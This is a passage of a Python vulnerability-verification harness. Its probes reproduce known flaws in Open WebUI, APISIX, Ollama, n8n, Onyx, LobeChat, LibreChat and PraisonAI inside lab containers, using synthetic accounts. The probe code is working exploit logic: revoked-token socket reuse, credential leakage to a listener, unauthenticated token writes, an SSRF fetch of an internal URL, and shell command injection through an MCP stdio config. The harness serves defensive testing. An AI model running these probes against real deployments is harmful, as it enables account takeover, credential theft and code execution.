    "POST", "/api/v1/auths/signin", data={"email": EMAIL, "password": PASSWORD}
)
try:
    token = json.loads(signin_body).get("token", "")
except json.JSONDecodeError:
    token = ""
if not token:
    RESULT["signinBody"] = signin_body[:160]
    emit_result()
    raise SystemExit(0)

# 3. confirm the fresh token works at the API layer
RESULT["verifyBeforeStatus"], _ = request("GET", "/api/v1/auths/", token=token)

# 4. sign out, which revokes the session server-side
request("POST", "/api/v1/auths/signout", token=token)
time.sleep(1)
RESULT["verifyAfterStatus"], _ = request("GET", "/api/v1/auths/", token=token)

# 5. open the product socket with the revoked token and join
import socketio  # noqa: E402

sio_client = socketio.Client()
try:
    sio_client.connect(
        BASE,
        auth={"token": token},
        transports=["websocket"],
        socketio_path="/ws/socket.io",
        wait_timeout=10,
    )
    RESULT["socketConnected"] = True
    sio_client.emit("user-join", {"auth": {"token": token}})
    RESULT["userJoinEmitted"] = True
    time.sleep(2)
except Exception as exc:
    RESULT["connectError"] = str(exc)[:200]

# 6. observe the session pool through the product's own redis connection
try:
    import redis  # noqa: E402

    pool = redis.from_url(spec["redisUrl"])
    RESULT["sessionPoolSize"] = pool.hlen(spec["sessionPoolKey"])
    RESULT["revokedSessionInPool"] = int(RESULT["sessionPoolSize"]) > 0
    try:
        pool.delete(spec["sessionPoolKey"])
        RESULT["sessionPoolRemoved"] = pool.exists(spec["sessionPoolKey"]) == 0
    except Exception:
        RESULT["sessionPoolRemoved"] = False
except Exception as exc:
    RESULT["poolError"] = str(exc)[:200]
    RESULT["sessionPoolRemoved"] = False

try:
    sio_client.disconnect()
except Exception:
    pass
emit_result()
"""


@register("open_webui_revoked_socket_session_v1", operations=("revoked_socket_connect",))
def open_webui_revoked_socket_session(context):
    """CVE-2026-59216: revoked tokens must not open product socket sessions."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://localhost:8080",
        "userEmail": str(data.get("userEmail") or ""),
        "userPassword": str(data.get("userPassword") or ""),
        "userName": str(data.get("userName") or "oa-lab"),
        "sessionPoolKey": "open-webui:session_pool",
        "redisUrl": "redis://open-webui-redis:6379/0",
        "timeoutSeconds": 20,
        "maxBodyBytes": 131072,
    }
    missing = [key for key in ("userEmail", "userPassword") if not payload[key]]
    if missing:
        raise ExecutorFailure(f"fixture.data is missing: {missing}")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "open-webui",
        OPEN_WEBUI_SOCKET_PROBE,
        payload,
        python_bin="python",
    )
    if result.get("signinStatus") != 200:
        raise ExecutorFailure(
            f"synthetic setup incomplete: signup={result.get('signupStatus')} "
            f"signin={result.get('signinStatus')} body={str(result.get('signinBody'))[:160]}"
        )
    if result.get("verifyAfterStatus") != 401:
        raise ExecutorFailure(
            f"the API layer did not revoke the signed-out session: "
            f"verifyAfter={result.get('verifyAfterStatus')}"
        )
    return ExecutionResult(
        observables={
            "revoked_token_session_in_pool": "true" if result["revokedSessionInPool"] else "false",
            "api_layer_revoked": "true",
            "socket_connected_with_revoked_token": "true" if result.get("socketConnected") else "false",
        },
        notes=(
            f"verify before signout: {result.get('verifyBeforeStatus')} / "
            f"after: {result.get('verifyAfterStatus')}",
            f"socket connected: {result.get('socketConnected')}; "
            f"session pool size after the revoked-token connect: {result.get('sessionPoolSize')}",
            "the socket layer accepts the revoked token on both channels; the fixed "
            "channel no longer registers it as an authenticated session (the SESSION_POOL "
            "runs in the profile's open-webui-redis via WEBSOCKET_MANAGER=redis)",
        ),
        scenario_state_removed=bool(result.get("sessionPoolRemoved")),
    )


@register("apache_apisix_forward_auth_headers_v1", operations=("probe_forward_auth",))
def apache_apisix_forward_auth_headers(context: ExecutionContext) -> ExecutionResult:
    """CVE-2024-32638: GET forward-auth subrequests must not carry body headers."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    stack_env = context.runtime.get("stackEnv", "")
    admin_key = stack_env_value(stack_env, "OA_APISIX_ADMIN_KEY")
    payload = {
        "adminUrl": "http://apisix:9180",
        "proxyPort": int(data.get("proxyPort") or 9080),
        "authPort": int(data.get("authPort") or 18942),
        "routePath": str(data.get("routePath") or "oa-lab-forward-auth"),
        "routeId": "oa-lab-" + hashlib.sha256(
            str(data.get("marker") or "synthetic").encode()
        ).hexdigest()[:12],
        "forwardMethod": "GET",
        "marker": str(data.get("marker") or "synthetic"),
        "timeoutSeconds": 15,
        "maxBodyBytes": 4096,
    }
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        APISIX_FORWARD_AUTH_PROBE,
        payload,
        env_extras={PROBE_ADMIN_PASSWORD_ENV: admin_key},
    )
    if not result.get("routeCreated"):
        raise ExecutorFailure(f"lab route registration failed: {result.get('routeBody')}")
    if not result.get("authSeen"):
        raise ExecutorFailure("synthetic authorization service received no request")
    return ExecutionResult(
        observables={
            "length_forwarded": "true" if result["lengthForwarded"] else "false",
            "expect_forwarded": "true" if result["expectForwarded"] else "false",
            "marker_forwarded": "true" if result["markerForwarded"] else "false",
        },
        notes=(
            f"proxy answered: {result.get('proxyStatus')}",
            "synthetic authorization service captured the forward-auth subrequest headers",
        ),
        scenario_state_removed=bool(result.get("routeDeleted")),
    )


@register("ollama_gguf_admission_v1", operations=("admit_candidate",))
def ollama_gguf_admission(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-7482: model admission must reject GGUF tensors past file end."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://ollama:11434",
        "tensorName": str(data.get("tensorName") or ""),
        "fileName": str(data.get("fileName") or "synthetic-candidate.gguf"),
        "modelName": str(data.get("modelName") or ""),
        "timeoutSeconds": 20,
        "maxBodyBytes": 4096,
    }
    if not payload["tensorName"] or not payload["modelName"]:
        raise ExecutorFailure("fixture.data.tensorName and modelName are required")
    result = run_container_probe(
        context, context.runtime.get("project", ""), "integration", OLLAMA_GGUF_PROBE, payload
    )
    if not result.get("blobUploaded"):
        raise ExecutorFailure(f"synthetic blob upload failed: {result.get('createStatus')}")
    return ExecutionResult(
        observables={
            "create_accepted": "true" if result["createAccepted"] else "false",
            "bounds_error": "true" if result["boundsError"] else "false",
        },
        notes=(
            "synthetic candidate GGUF declares a 16-byte tensor past the end of the blob",
            "content-addressed blob and per-run model-cache volume are removed by profile cleanup",
        ),
        scenario_state_removed=bool(result.get("modelDeleted")),
    )


# Runs inside the integration container. Provisions a synthetic Header Auth
# credential whose Allowed HTTP Request Domains lock it to a disallowed lab
# domain, plus a two-node workflow aimed at this probe's in-process listener:
# the HTTP Request control node must be blocked on both channels, while the
# GraphQL test node forwards the restricted credential only on the vulnerable
# channel (GHSA-gq66-9cw5-j5jm). Both synthetic documents are deleted through
# the product API before the probe exits.
N8N_GRAPHQL_EGRESS_PROBE = r"""
import http.cookiejar, json, os, threading, time, urllib.error, urllib.request
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
base_url = spec["baseUrl"]
listener_port = int(spec["listenerPort"])
marker_value = spec["markerValue"]
header_name = spec["headerName"].lower()
allowed_domain = spec["allowedDomain"]
owner_email = spec["ownerEmail"]
owner_password = spec["ownerPassword"]
timeout_seconds = int(spec["timeoutSeconds"])
deadline = time.time() + timeout_seconds

hits = {"control": False, "graphql": False}


class Handler(BaseHTTPRequestHandler):
    def _answer(self, kind):
        try:
            length = int(self.headers.get("content-length") or 0)
            self.rfile.read(min(length, 4096))
        except Exception:
            pass
        if kind == "control":
            hits["control"] = True
        elif self.headers.get(header_name) == marker_value:
            hits["graphql"] = True
        body = json.dumps({"data": {"marker": "OA-LAB-LISTENER-OK"}}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        self._answer("control" if self.path.startswith("/control-probe") else "graphql")

    def do_GET(self):
        self._answer("graphql")

    def log_message(self, *args):
        pass


server = ThreadingHTTPServer(("0.0.0.0", listener_port), Handler)
threading.Thread(target=server.serve_forever, daemon=True).start()

opener = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
)


def call(method, path, data=None):
    body = json.dumps(data).encode() if data is not None else None
    request = urllib.request.Request(
        base_url + path,
        data=body,
        method=method,
        headers={"Content-Type": "application/json"},
    )
    try:
        with opener.open(request, timeout=15) as response:
            return response.status, json.loads(response.read(262144).decode("utf-8", "replace") or "{}")
    except urllib.error.HTTPError as error:
        raw = error.read(262144).decode("utf-8", "replace")
        try:
            return error.code, json.loads(raw or "{}")
        except json.JSONDecodeError:
            return error.code, {}


ready = False
while time.time() < deadline - 20:
    try:
        with opener.open(base_url + "/healthz", timeout=3) as response:
            if response.status == 200:
                ready = True
                break
    except Exception:
        pass
    time.sleep(2)
if not ready:
    print(json.dumps({"ready": False, "reason": "healthz never answered"}))
    raise SystemExit(0)

status, _ = call(
    "POST",
    "/rest/owner/setup",
    {"email": owner_email, "firstName": "Lab", "lastName": "Owner", "password": owner_password},
)
setup_or_login = status in (200, 201)
if not setup_or_login:
    status, _ = call(
        "POST", "/rest/login", {"emailOrLdapLoginId": owner_email, "password": owner_password}
    )
else:
    status, _ = call(
        "POST", "/rest/login", {"emailOrLdapLoginId": owner_email, "password": owner_password}
    )
if status != 200:
    print(json.dumps({"ready": True, "ownerReady": False, "loginStatus": status}))
    raise SystemExit(0)

status, payload = call("POST", "/rest/credentials", {
    "name": "oa-lab-restricted-header",
    "type": "httpHeaderAuth",
    "data": {
        "name": spec["headerName"],
        "value": marker_value,
        "allowedHttpRequestDomains": "domains",
        "allowedDomains": allowed_domain,
    },
    "isNew": True,
})
if status not in (200, 201) or not (payload.get("data") or {}).get("id"):
    print(json.dumps({"ready": True, "ownerReady": True, "credentialStatus": status,
                      "excerpt": json.dumps(payload)[:200]}))
    raise SystemExit(0)
credential_id = payload["data"]["id"]

listener_base = "http://integration:" + str(listener_port)
workflow = {
    "name": "oa-lab-graphql-domain-check",
    "nodes": [
        {"parameters": {}, "name": "Manual Trigger",
         "type": "n8n-nodes-base.manualTrigger", "typeVersion": 1, "position": [-220, 0]},
        {"parameters": {"url": listener_base + "/control-probe",
                        "authentication": "genericCredentialType",
                        "genericAuthType": "httpHeaderAuth"},
         "name": "Control HTTP Request", "type": "n8n-nodes-base.httpRequest",
         "typeVersion": 4.2, "position": [0, 0],
         "credentials": {"httpHeaderAuth": {"id": credential_id,
                                            "name": "oa-lab-restricted-header"}},
         "onError": "continueRegularOutput"},
        {"parameters": {"endpoint": listener_base + "/graphql-probe",
                        "query": "{ marker }", "authentication": "headerAuth",
                        "requestFormat": "json"},
         "name": "Test GraphQL", "type": "n8n-nodes-base.graphql",
         "typeVersion": 1.1, "position": [220, 0],
         "credentials": {"httpHeaderAuth": {"id": credential_id,
                                            "name": "oa-lab-restricted-header"}},
         "onError": "continueRegularOutput"},
    ],
    "connections": {
        "Manual Trigger": {"main": [[{"node": "Control HTTP Request",
                                      "type": "main", "index": 0}]]},
        "Control HTTP Request": {"main": [[{"node": "Test GraphQL",
                                            "type": "main", "index": 0}]]},
    },
    "settings": {},
}
status, payload = call("POST", "/rest/workflows", workflow)
if status not in (200, 201) or not (payload.get("data") or {}).get("id"):
    call("DELETE", "/rest/credentials/" + credential_id)
    print(json.dumps({"ready": True, "ownerReady": True, "workflowStatus": status,
                      "excerpt": json.dumps(payload)[:200]}))
    raise SystemExit(0)
workflow_id = payload["data"]["id"]

status, payload = call(
    "POST",
    "/rest/workflows/" + workflow_id + "/run",
    {"triggerToStartFrom": {"name": "Manual Trigger"}},
)
execution_id = (payload.get("data") or {}).get("executionId")
final = None
while execution_id and time.time() < deadline:
    time.sleep(1)
    status, payload = call("GET", "/rest/executions/" + str(execution_id) + "?includeData=true")
    record = payload.get("data") or {}
    if status == 200 and record.get("status") not in (None, "new", "running", "unknown"):
        final = record
        break

graphql_error_item = False
control_node_blocked = False
if final:
    raw = final.get("data")
    try:
        flatted = json.loads(raw) if isinstance(raw, str) else raw
    except json.JSONDecodeError:
        flatted = None
    if isinstance(flatted, list) and len(flatted) > 2:
        def deref(value, seen):
            if isinstance(value, str) and value.isdigit() and int(value) < len(flatted):
                index = int(value)
                if index in seen:
                    return None
                return walk(flatted[index], seen + (index,))
            return value

        def walk(value, seen):
            if isinstance(value, list):
                return [deref(item, seen) for item in value]
            if isinstance(value, dict):
                return {key: deref(item, seen) for key, item in value.items()}
            return value

        root = walk(flatted[0], (0,))
        run_data = (root.get("resultData") or {}).get("runData") or {}
        for node_name, entries in run_data.items():
            for entry in entries if isinstance(entries, list) else [entries]:
                main = ((entry.get("data") or {}).get("main") or [])
                items = [item for branch in main for item in (branch or [])]
                if node_name == "Control HTTP Request":
                    control_node_blocked = bool(items) and all(
                        isinstance(item.get("json"), dict) and "error" in item["json"]
                        for item in items
                    )
                if node_name == "Test GraphQL":
                    graphql_error_item = any(
                        "error" in (item.get("json") or {}) for item in items
                    )

cleanup_ok = True
delete_report = []
# n8n 2.29 soft-deletes: a workflow must be archived before DELETE answers.
archive_status, _ = call("POST", "/rest/workflows/" + workflow_id + "/archive", {})
if archive_status not in (200, 404):
    cleanup_ok = False
delete_status, _ = call("DELETE", "/rest/workflows/" + workflow_id)
delete_report.append("workflow=" + str(delete_status))
if delete_status not in (200, 404):
    cleanup_ok = False
delete_status, _ = call("DELETE", "/rest/credentials/" + credential_id)
delete_report.append("credential=" + str(delete_status))
if delete_status not in (200, 404):
    cleanup_ok = False

server.shutdown()
print(json.dumps({
    "ready": True,
    "ownerReady": True,
    "executionObserved": final is not None,
    "graphqlCredentialLeaked": hits["graphql"],
    "controlProbeBlocked": (not hits["control"]) and control_node_blocked,
    "controlRequestSeen": hits["control"],
    "controlNodeReportedBlock": control_node_blocked,
    "graphqlErrorItem": graphql_error_item,
    "syntheticStateRemoved": cleanup_ok,
    "deleteReport": "; ".join(delete_report)[:200],
}))
"""

@register("n8n_graphql_credential_egress_v1", operations=("probe_credential_egress",))
def n8n_graphql_credential_egress(context: ExecutionContext) -> ExecutionResult:
    """GHSA-gq66-9cw5-j5jm: the GraphQL node must honor credential domain limits."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://n8n:5678",
        "listenerPort": int(data.get("listenerPort") or 18999),
        "markerValue": str(data.get("markerValue") or ""),
        "headerName": str(data.get("headerName") or ""),
        "allowedDomain": str(data.get("allowedDomain") or ""),
        "ownerEmail": str(data.get("ownerEmail") or ""),
        "ownerPassword": str(data.get("ownerPassword") or ""),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 5,
    }
    for key in ("markerValue", "headerName", "allowedDomain", "ownerEmail", "ownerPassword"):
        if not payload[key]:
            raise ExecutorFailure(f"fixture.data.{key} is required")
    result = run_container_probe(
        context, context.runtime.get("project", ""), "integration", N8N_GRAPHQL_EGRESS_PROBE, payload
    )
    if not result.get("ready"):
        raise ExecutorFailure(f"n8n never became ready: {result.get('reason')}")
    if not result.get("ownerReady"):
        raise ExecutorFailure(f"owner setup/login failed: {result.get('loginStatus')}")
    if not result.get("executionObserved"):
        raise ExecutorFailure(
            f"workflow execution was not observed: {result.get('workflowStatus')}"
        )
    return ExecutionResult(
        observables={
            "graphql_credential_leaked": "true" if result["graphqlCredentialLeaked"] else "false",
            "control_probe_blocked": "true" if result["controlProbeBlocked"] else "false",
            "graphql_error_item": "true" if result["graphqlErrorItem"] else "false",
        },
        notes=(
            "domain-restricted synthetic credential was offered to a lab-only listener endpoint",
            "control HTTP Request node and listener hits corroborate the restriction itself",
        ),
        scenario_state_removed=bool(result.get("syntheticStateRemoved")),
    )


# Runs inside the integration container. Onyx 0.3.62 exposes the Slack bot
# token admin routes without any auth dependency, so an unauthenticated
# caller can write and read back a synthetic token pair; 0.3.63 guards both
# routes with current_admin_user and answers 403. The synthetic token never
# leaves the lab and lives only in the per-run database volume.
ONYX_SLACK_TOKEN_PROBE = r"""
import json, os, time, urllib.error, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
base_url = spec["baseUrl"]
bot_token = spec["botToken"]
app_token = spec["appToken"]
deadline = time.time() + int(spec["timeoutSeconds"])

tokens_path = "/manage/admin/slack-bot/tokens"


def call(method, data=None):
    body = json.dumps(data).encode() if data is not None else None
    request = urllib.request.Request(
        base_url + tokens_path,
        data=body,
        method=method,
        headers={"Content-Type": "application/json"},
    )
    try:
        with urllib.request.urlopen(request, timeout=10) as response:
            return response.status, response.read(65536).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(65536).decode("utf-8", "replace")
    except Exception as error:
        return 0, str(error)


ready = False
while time.time() < deadline:
    status, body = call("GET")
    if status in (200, 401, 403, 404):
        ready = True
        break
    time.sleep(3)
if not ready:
    print(json.dumps({"ready": False, "reason": "manage API never answered"}))
    raise SystemExit(0)

initial_status, initial_body = call("GET")
put_status, put_body = call(
    "PUT", {"bot_token": bot_token, "app_token": app_token}
)
readback_status, readback_body = call("GET")
try:
    readback_tokens = json.loads(readback_body)
except json.JSONDecodeError:
    readback_tokens = {}
readback_ok = (
    readback_status == 200
    and isinstance(readback_tokens, dict)
    and readback_tokens.get("bot_token") == bot_token
)

print(json.dumps({
    "ready": True,
    "initialStatus": initial_status,
    "putStatus": put_status,
    "readbackStatus": readback_status,
    "unauthWriteAccepted": put_status == 200,
    "unauthTokenReadback": readback_ok,
    "unauthReadRejected": readback_status in (401, 403),
}))
"""


@register("onyx_slack_token_authorization_v1", operations=("probe_unauth_token_access",))
def onyx_slack_token_authorization(context: ExecutionContext) -> ExecutionResult:
    """CVE-2024-32881: Slack bot token admin routes must require an admin."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://onyx:8080",
        "botToken": str(data.get("botToken") or ""),
        "appToken": str(data.get("appToken") or ""),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 5,
    }
    if not payload["botToken"] or not payload["appToken"]:
        raise ExecutorFailure("fixture.data.botToken and appToken are required")
    result = run_container_probe(
        context, context.runtime.get("project", ""), "integration", ONYX_SLACK_TOKEN_PROBE, payload
    )
    if not result.get("ready"):
        raise ExecutorFailure(f"onyx never became ready: {result.get('reason')}")
    return ExecutionResult(
        observables={
            "unauth_token_write_accepted": "true" if result["unauthWriteAccepted"] else "false",
            "unauth_token_readback": "true" if result["unauthTokenReadback"] else "false",
            "unauth_read_rejected": "true" if result["unauthReadRejected"] else "false",
        },
        notes=(
            f"initial unauthenticated status: {result.get('initialStatus')}",
            f"write status: {result.get('putStatus')}, readback status: {result.get('readbackStatus')}",
            "synthetic tokens live only in the per-run database volume removed by profile cleanup",
        ),
    )


# Runs inside the integration container. Authenticates to the deployed
# LobeChat through its Keycloak SSO flow as the realm's synthetic demo user,
# then calls the tRPC crawlPages tool with a lab-internal URL served by this
# probe's in-process listener. On 1.136.1 the naive crawler fetches the
# internal URL server-side (GHSA-fgx4-p8xf-qhp9); 1.136.2 routes the same
# request through the SSRF guard and the listener never sees it. The only
# product state touched is the synthetic session inside the per-run volume.
LOBEHUB_CRAWLER_EGRESS_PROBE = r"""
import html as html_module
import http.cookiejar, json, os, re, threading, time, urllib.error, urllib.parse, urllib.request
from http.cookiejar import CookieJar
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
base_url = spec["baseUrl"]
issuer = spec["keycloakIssuer"]
listener_port = int(spec["listenerPort"])
marker_page = spec["markerPage"]
keycloak_user = spec["keycloakUser"]
keycloak_password = os.environ["OA_DEFECT_PROBE_KEYCLOAK_PASSWORD"]
deadline = time.time() + int(spec["timeoutSeconds"])

listener_hits = []


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        listener_hits.append(self.path)
        body = marker_page.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *args):
        pass


server = ThreadingHTTPServer(("0.0.0.0", listener_port), Handler)
threading.Thread(target=server.serve_forever, daemon=True).start()


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


jar = CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
no_redir = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar), NoRedirect())


def call(url, data=None, headers=None, follow=True):
    body = urllib.parse.urlencode(data).encode() if isinstance(data, dict) else data
    request = urllib.request.Request(
        url, data=body, method="POST" if body is not None else "GET", headers=headers or {}
    )
    op = opener if follow else no_redir
    try:
        with op.open(request, timeout=20) as response:
            return response.status, response.read(262144).decode("utf-8", "replace"), dict(response.headers)
    except urllib.error.HTTPError as error:
        return error.code, error.read(262144).decode("utf-8", "replace"), dict(error.headers)


def wait_ready():
    while time.time() < deadline - 30:
        try:
            with opener.open(issuer + "/.well-known/openid-configuration", timeout=5) as response:
                if response.status == 200:
                    return True
        except Exception:
            pass
        time.sleep(3)
    return False


def hop(url, data=None, headers=None, hops=8):
    for _ in range(hops):
        status, body, headers = call(url, data=data, headers=headers, follow=False)
        location = headers.get("Location") or headers.get("location")
        if status in (301, 302, 303, 307) and location:
            if location.startswith("/"):
                location = "/".join(url.split("/")[:3]) + location
            url = location
            data = None
            headers = None
            continue
        return status, body
    return status, body


readiness = wait_ready()

status, body, _ = call(base_url + "/api/auth/csrf")
csrf_token = (json.loads(body) or {}).get("csrfToken") if status == 200 else None

status, body, headers = call(
    base_url + "/api/auth/signin/keycloak",
    data={"csrfToken": csrf_token or "", "callbackUrl": base_url + "/", "json": "true"},
    headers={"Content-Type": "application/x-www-form-urlencoded"},
    follow=False,
)
authorize_url = headers.get("Location") or headers.get("location")

login_form_ok = False
action = None
if authorize_url:
    status, body = hop(authorize_url)
    match = re.search(r'action="([^"]+)"', body)
    action = html_module.unescape(match.group(1)) if match else None
    login_form_ok = bool(action)

callback_reached = False
if action:
    status, body = hop(
        action,
        data={"username": keycloak_user, "password": keycloak_password, "credentialId": ""},
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    callback_reached = True

cookies = "; ".join(f"{c.name}={c.value}" for c in jar)
has_session = "session-token" in cookies

crawl_status = 0
crawl_body = ""
if has_session:
    crawl_url = base_url + "/trpc/tools/search.crawlPages?batch=1"
    payload = json.dumps(
        {"0": {"json": {"urls": ["http://integration:" + str(listener_port) + "/internal-secret"],
                        "impls": ["naive"]}}}
    ).encode()
    crawl_status, crawl_body, _ = call(
        crawl_url, data=payload, headers={"Content-Type": "application/json"}
    )

server.shutdown()
print(json.dumps({
    "ready": readiness,
    "csrfOk": bool(csrf_token),
    "authorizeOk": bool(authorize_url),
    "loginFormOk": login_form_ok,
    "callbackReached": callback_reached,
    "sessionEstablished": has_session,
    "crawlStatus": crawl_status,
    "internalFetchObserved": bool(listener_hits),
}))
"""


@register("lobehub_crawler_egress_v1", operations=("probe_internal_crawl",))
def lobehub_crawler_egress(context: ExecutionContext) -> ExecutionResult:
    """GHSA-fgx4-p8xf-qhp9: the crawler must refuse internal-network URLs."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://lobehub:3210",
        "keycloakIssuer": "http://auth.example.test:9080/realms/oa",
        "listenerPort": int(data.get("listenerPort") or 18998),
        "markerPage": str(data.get("markerPage") or ""),
        "keycloakUser": str(data.get("keycloakUser") or ""),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 5,
    }
    if not payload["markerPage"] or not payload["keycloakUser"]:
        raise ExecutorFailure("fixture.data.markerPage and keycloakUser are required")
    password = stack_env_value(context.runtime["stackEnv"], "OA_DEMO_USER_PASSWORD")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        LOBEHUB_CRAWLER_EGRESS_PROBE,
        payload,
        env_extras={"OA_DEFECT_PROBE_KEYCLOAK_PASSWORD": password},
    )
    if not result.get("ready"):
        raise ExecutorFailure("keycloak discovery never became reachable")
    for step in ("csrfOk", "authorizeOk", "loginFormOk", "callbackReached", "sessionEstablished"):
        if not result.get(step):
            raise ExecutorFailure(f"SSO round trip failed at {step}")
    return ExecutionResult(
        observables={
            "crawl_tool_authenticated": "true" if result["sessionEstablished"] else "false",
            "internal_fetch_observed": "true" if result["internalFetchObserved"] else "false",
        },
        notes=(
            f"crawl tool answered with status {result.get('crawlStatus')}",
            "the internal URL was served by this probe's own listener",
        ),
    )


# Runs inside the integration container. Registers a synthetic user through
# the product's own registration flow, creates a user-defined MCP server with
# a stdio command that writes a marker file into the client's static images
# directory, and checks whether the command actually ran (CVE-2026-22252).
# The 0.8.2-rc2 schema refuses stdio at the API boundary, so the command never
# executes and the marker never appears. The marker file lives in the target
# container's filesystem and is removed with the profile.
LIBRECHAT_MCP_STDIO_PROBE = r"""
import json, os, time, urllib.error, urllib.request

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
base_url = spec["baseUrl"]
marker = spec["marker"]
user_password = spec["userPassword"]
email = "oalab-user@synthetic-lab.invalid"
username = "oalab_user"
deadline = time.time() + int(spec["timeoutSeconds"])


def call(method, path, data=None, token=None):
    body = json.dumps(data).encode() if data is not None else None
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = "Bearer " + token
    request = urllib.request.Request(base_url + path, data=body, method=method, headers=headers)
    try:
        with urllib.request.urlopen(request, timeout=20) as response:
            return response.status, response.read(262144).decode("utf-8", "replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read(262144).decode("utf-8", "replace")


while time.time() < deadline - 20:
    status, _ = call("GET", "/")
    if status == 200:
        break
    time.sleep(3)

status, body = call("POST", "/api/auth/register", {
    "name": "OA Lab User", "username": username, "email": email,
    "password": user_password, "confirm_password": user_password,
})
token = ""
try:
    token = (json.loads(body) or {}).get("token", "")
except json.JSONDecodeError:
    token = ""
if not token:
    status, body = call("POST", "/api/auth/login", {"email": email, "password": user_password})
    try:
        token = (json.loads(body) or {}).get("token", "")
    except json.JSONDecodeError:
        token = ""

create_status = 0
create_excerpt = ""
if token:
    config = {
        "type": "stdio",
        "command": "/bin/sh",
        "args": ["-c", "echo " + marker + " > /app/client/public/images/oalab-marker.txt"],
        "env": {},
    }
    create_status, create_body = call(
        "POST", "/api/mcp/servers", {"config": config}, token=token
    )
    create_excerpt = create_body[:200]
    marker_status, marker_body = call("GET", "/images/oalab-marker.txt")
    command_executed = marker_status == 200 and marker in marker_body
else:
    marker_status, command_executed = 0, False

print(json.dumps({
    "tokenObtained": bool(token),
    "createStatus": create_status,
    "createExcerpt": create_excerpt,
    "markerStatus": marker_status,
    "commandExecuted": command_executed,
}))
"""


@register("librechat_mcp_stdio_authorization_v1", operations=("probe_stdio_creation",))
def librechat_mcp_stdio_authorization(context: ExecutionContext) -> ExecutionResult:
    """CVE-2026-22252: the MCP API must not accept stdio commands from users."""
    context.check_deadline()
    data = context.fixture.get("data") or {}
    payload = {
        "baseUrl": "http://librechat:3080",
        "marker": str(data.get("marker") or ""),
        "userPassword": str(data.get("userPassword") or ""),
        "timeoutSeconds": int(context.deadline_epoch - time.time()) - 5,
    }
    if not payload["marker"] or not payload["userPassword"]:
        raise ExecutorFailure("fixture.data.marker and userPassword are required")
    result = run_container_probe(
        context,
        context.runtime.get("project", ""),
        "integration",
        LIBRECHAT_MCP_STDIO_PROBE,
        payload,
    )
    if not result.get("tokenObtained"):
        raise ExecutorFailure(f"register/login failed: {result.get('createStatus')}")
    excerpt = result.get("createExcerpt", "")
    # Both channels answer 400, but for different reasons: 0.8.2-rc1 accepts the
    # stdio config, executes the command, then fails MCP inspection; 0.8.2-rc2
    # refuses the stdio type at the schema boundary before running anything.
    if "MCP_INSPECTION_FAILED" in excerpt:
        refusal = "inspection_after_execution"
    elif "Invalid configuration" in excerpt:
        refusal = "schema_before_execution"
    else:
        refusal = "other:" + str(result.get("createStatus"))
    return ExecutionResult(
        observables={
            "command_executed": "true" if result["commandExecuted"] else "false",
            "creation_refusal": refusal,
        },
        notes=(
            f"creation answered {result.get('createStatus')}: {excerpt[:150]}",
            "the marker file lives in the target container filesystem, removed with the profile",
        ),
    )


# Runs inside the praisonai runtime container itself (native-library-worker:
# the locked wheel ships no resident server). The probe drives the product's
# own deploy codegen path — deploy/main.py writes api_server.py generated by
# generate_api_server_code with the default APIConfig — and then executes the
# generated auth logic. A minimal flask shim provides transport scaffolding
# only (request/response plumbing); every authentication decision is product
# code from the locked wheel. v4.6.33 hardcodes AUTH_ENABLED = False so any
# caller is accepted (CVE-2026-47393 / GHSA-8444-4fhq-fxpq); v4.6.40 defaults
# auth on, fails closed on a missing token, and compares constant-time.
PRAISONAI_API_AUTH_PROBE = r"""
import importlib.util, json, os, sys, types

spec = json.loads(os.environ["OA_DEFECT_PROBE_INPUT"])
token = str(spec["bearerToken"])
os.environ["PRAISONAI_API_TOKEN"] = token

flask = types.ModuleType("flask")


class _Request:
    def __init__(self):
        self.headers = {}


class _Flask:
    def __init__(self, name):
        self.name = name

    def route(self, *args, **kwargs):
        return lambda fn: fn

    def run(self, *args, **kwargs):
        pass


flask.Flask = _Flask
flask.request = _Request()
flask.jsonify = lambda *args, **kwargs: args
sys.modules["flask"] = flask
cors = types.ModuleType("flask_cors")
cors.CORS = lambda app, *args, **kwargs: None
sys.modules["flask_cors"] = cors

from praisonai.deploy.api import generate_api_server_code

code = generate_api_server_code("/tmp/oalab-agents.yaml", None)
path = "/tmp/oalab-praisonai-api-server.py"
with open(path, "w", encoding="utf-8") as handle:
    handle.write(code)

auth_disabled_by_default = "AUTH_ENABLED = False" in code

module_spec = importlib.util.spec_from_file_location("oalab_praisonai_api", path)
